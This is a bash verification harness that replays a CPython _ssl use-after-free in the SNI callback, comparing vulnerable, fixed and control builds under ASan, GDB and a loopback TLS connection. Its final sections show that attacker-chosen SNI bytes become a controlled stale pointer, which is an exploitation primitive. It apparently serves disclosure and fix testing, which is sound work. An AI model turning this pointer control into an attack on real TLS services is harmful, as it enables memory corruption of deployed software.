#!/usr/bin/env bash
# Replay CVE-2026-19445 against pinned CPython ASan/plain builds.
# TLS is MemoryBIO-only; no socket, port or external host is contacted.
set -u
here=$(cd "$(dirname "$0")/.." && pwd)
cd "$here"
ev=evidence
vuln=build/Python-3.14.7/python
fixed=build/Python-3.14.8/python
plain=build/plain-3.14.7/python
mkdir -p "$ev"
pass=0
fail=0
# Local self-signed fixture; regenerate on a clean archive (never committed).
if [ ! -f harness/cert.pem ] || [ ! -f harness/key.pem ]; then
    openssl req -x509 -newkey rsa:2048 -nodes -sha256 -days 3650 \
        -subj '/CN=localhost' -addext 'subjectAltName=DNS:localhost' \
        -keyout harness/key.pem -out harness/cert.pem > /dev/null 2>&1 || exit 1
fi
ck() {
    if eval "$2"; then echo "PASS $1"; pass=$((pass+1)); else echo "FAIL $1"; fail=$((fail+1)); fi
}
run_case() {
    local name=$1 py=$2
    shift 2
    PYTHONMALLOC=malloc ASAN_OPTIONS='detect_leaks=0:halt_on_error=1:symbolize=1' \
        timeout 60 "$py" harness/sni_uaf.py --label "$name" "$@" \
        > "$ev/$name" 2>&1
    echo $? > "$ev/$name.rc"
}
rc_is() { test "$(cat "$ev/$1.rc")" -eq "$2"; }
run_wire() {
    local name=$1 py=$2
    shift 2
    PYTHONMALLOC=malloc ASAN_OPTIONS='detect_leaks=0:halt_on_error=1:symbolize=1' \
        timeout 60 "$py" harness/sni_uaf_wire.py --label "$name" "$@" \
        > "$ev/$name" 2>&1
    echo $? > "$ev/$name.rc"
}

echo "== pins and builds =="
ck pins "sha256sum -c PINS.sha256"
ck vuln-asan-built "test -x $vuln"
ck fixed-asan-built "test -x $fixed"
ck plain-built "test -x $plain"

echo "== pinned vulnerable build: ASan UAF on second ClientHello =="
run_case vuln-asan-hrr "$vuln"
ck vuln-asan-rc "rc_is vuln-asan-hrr 1"
ck vuln-asan-report "grep -q 'ERROR: AddressSanitizer: heap-use-after-free' $ev/vuln-asan-hrr"
ck vuln-asan-read "grep -q 'READ of size 8' $ev/vuln-asan-hrr"
ck vuln-asan-sink "grep -q '_servername_callback Modules/_ssl.c:4680' $ev/vuln-asan-hrr"
ck vuln-asan-free "grep -q 'context_dealloc Modules/_ssl.c:3356' $ev/vuln-asan-hrr"
ck vuln-asan-alloc "grep -q '_ssl__SSLContext_impl Modules/_ssl.c:3196' $ev/vuln-asan-hrr"
ck vuln-asan-libssl "grep -q 'libssl.so.3' $ev/vuln-asan-hrr"

echo "== fixed build: no stale callback after context switch =="
run_case fixed-asan-hrr "$fixed"
ck fixed-asan-rc "rc_is fixed-asan-hrr 0"
ck fixed-asan-clean "! grep -q AddressSanitizer $ev/fixed-asan-hrr"
ck fixed-asan-handshake "grep -q HANDSHAKE_OK=True $ev/fixed-asan-hrr"
ck fixed-asan-one-call "grep -q 'SNI_CALLS=1' $ev/fixed-asan-hrr"
ck fixed-asan-cipher "grep -q 'CIPHER=TLS_AES' $ev/fixed-asan-hrr"

echo "== retained-reference control on vulnerable build =="
run_case vuln-asan-retain "$vuln" --retain
ck vuln-retain-rc "rc_is vuln-asan-retain 0"
ck vuln-retain-clean "! grep -q AddressSanitizer $ev/vuln-asan-retain"
ck vuln-retain-handshake "grep -q HANDSHAKE_OK=True $ev/vuln-asan-retain"
ck vuln-retain-alive "grep -q 'DISPATCH_DEAD_AFTER_HANDSHAKE=False' $ev/vuln-asan-retain"
ck vuln-retain-two-calls "grep -q 'SNI_CALLS=2' $ev/vuln-asan-retain"

echo "== no-HRR control on vulnerable build =="
run_case vuln-asan-no-hrr "$vuln" --no-hrr
ck vuln-nohrr-rc "rc_is vuln-asan-no-hrr 0"
ck vuln-nohrr-clean "! grep -q AddressSanitizer $ev/vuln-asan-no-hrr"
ck vuln-nohrr-handshake "grep -q HANDSHAKE_OK=True $ev/vuln-asan-no-hrr"
ck vuln-nohrr-one-call "grep -q 'SNI_CALLS=1' $ev/vuln-asan-no-hrr"

echo "== fixed-build controls =="
run_case fixed-asan-retain "$fixed" --retain
run_case fixed-asan-no-hrr "$fixed" --no-hrr
ck fixed-retain-rc "rc_is fixed-asan-retain 0"
ck fixed-nohrr-rc "rc_is fixed-asan-no-hrr 0"
ck fixed-retain-clean "! grep -q AddressSanitizer $ev/fixed-asan-retain"
ck fixed-nohrr-clean "! grep -q AddressSanitizer $ev/fixed-asan-no-hrr"
echo "== real loopback wire: pinned vulnerable/fixed and safe controls =="
run_wire vuln-asan-wire "$vuln"
run_wire fixed-asan-wire "$fixed"
run_wire vuln-asan-wire-retain "$vuln" --retain
run_wire vuln-asan-wire-nohrr "$vuln" --no-hrr
run_wire fixed-asan-wire-retain "$fixed" --retain
ck wire-vuln-rc "rc_is vuln-asan-wire 1"
ck wire-vuln-report "grep -q 'ERROR: AddressSanitizer: heap-use-after-free' $ev/vuln-asan-wire"
ck wire-vuln-read "grep -q 'READ of size 8 .* thread T1' $ev/vuln-asan-wire"
ck wire-vuln-sink "grep -q '_servername_callback Modules/_ssl.c:4680' $ev/vuln-asan-wire"
ck wire-vuln-port "grep -q '^LOOPBACK_PORT=' $ev/vuln-asan-wire"
ck wire-fixed-rc "rc_is fixed-asan-wire 0"
ck wire-fixed-clean "! grep -q AddressSanitizer $ev/fixed-asan-wire"
ck wire-fixed-client "grep -q CLIENT_HANDSHAKE_OK=True $ev/fixed-asan-wire"
ck wire-fixed-one-call "grep -q 'SERVER_SNI_CALLS=1' $ev/fixed-asan-wire"
ck wire-retain-rc "rc_is vuln-asan-wire-retain 0"
ck wire-retain-clean "! grep -q AddressSanitizer $ev/vuln-asan-wire-retain"
ck wire-retain-two-calls "grep -q 'SERVER_SNI_CALLS=2' $ev/vuln-asan-wire-retain"
ck wire-nohrr-rc "rc_is vuln-asan-wire-nohrr 0"
ck wire-nohrr-clean "! grep -q AddressSanitizer $ev/vuln-asan-wire-nohrr"
ck wire-nohrr-one-call "grep -q 'SERVER_SNI_CALLS=1' $ev/vuln-asan-wire-nohrr"
ck wire-fixed-retain-rc "rc_is fixed-asan-wire-retain 0"
ck wire-fixed-retain-clean "! grep -q AddressSanitizer $ev/fixed-asan-wire-retain"

echo "== plain-build release-mode crash and chosen stale slot =="
run_case plain-vuln-hrr "$plain"
run_case plain-vuln-tauf "$plain" --sni TAUFAAAA --sni-pointer
run_case plain-vuln-abcd "$plain" --sni ABCDAAAA --sni-pointer
run_case plain-slot-dump "$plain" --dump-slot
long_sni=$(python3 -c "print('.'.join(['A'*60]*4))")
run_case plain-long-sni "$plain" --sni "$long_sni" --dump-slot
ck plain-hrr-clean "rc_is plain-vuln-hrr 0"
ck plain-hrr-handshake "grep -q HANDSHAKE_OK=True $ev/plain-vuln-hrr"
ck plain-tauf-crash "rc_is plain-vuln-tauf 139"
ck plain-abcd-crash "rc_is plain-vuln-abcd 139"
ck plain-tauf-derived "grep -q 'POINTER_FROM_SNI=0x4141414146554154' $ev/plain-vuln-tauf"
ck plain-tauf-write "grep -q 'SLOT_WRITE_VALUE=0x4141414146554154' $ev/plain-vuln-tauf"
ck plain-abcd-derived "grep -q 'POINTER_FROM_SNI=0x4141414144434241' $ev/plain-vuln-abcd"
ck plain-abcd-write "grep -q 'SLOT_WRITE_VALUE=0x4141414144434241' $ev/plain-vuln-abcd"
ck plain-slot-null "grep -q 'SLOT_BYTES_BEFORE_SECOND_CH=0x0000000000000000' $ev/plain-slot-dump"
ck plain-slot-handshake "grep -q HANDSHAKE_OK=True $ev/plain-slot-dump"
ck plain-long-slot-null "grep -q 'SLOT_BYTES_BEFORE_SECOND_CH=0x0000000000000000' $ev/plain-long-sni"
ck plain-long-handshake "grep -q HANDSHAKE_OK=True $ev/plain-long-sni"
echo "== GDB chosen-pointer reach into the stale callback field =="
for pair in 'tauf TAUFAAAA 0x4141414146554154' 'abcd ABCDAAAA 0x4141414144434241'; do
    set -- $pair
    PYTHONMALLOC=malloc timeout 60 gdb -q -batch -ex 'set pagination off' \
        -ex 'run' -ex 'bt 6' -ex 'info registers rip' --args "$plain" \
        harness/sni_uaf.py --label "gdb-$1" --sni "$2" --sni-pointer \
        > "$ev/gdb-$1" 2>&1
    echo $? > "$ev/gdb-$1.rc"
done
ck gdb-tauf-value "grep -q 'Py_XINCREF (op=0x4141414146554154)' $ev/gdb-tauf"
ck gdb-tauf-sink "grep -q '_servername_callback .* at ./Modules/_ssl.c:4680' $ev/gdb-tauf"
ck gdb-tauf-segv "grep -q 'Program received signal SIGSEGV' $ev/gdb-tauf"
ck gdb-abcd-value "grep -q 'Py_XINCREF (op=0x4141414144434241)' $ev/gdb-abcd"
ck gdb-abcd-sink "grep -q '_servername_callback .* at ./Modules/_ssl.c:4680' $ev/gdb-abcd"
ck gdb-abcd-segv "grep -q 'Program received signal SIGSEGV' $ev/gdb-abcd"

echo "RUN_ALL_OK $pass PASS / $fail FAIL"
test "$fail" -eq 0
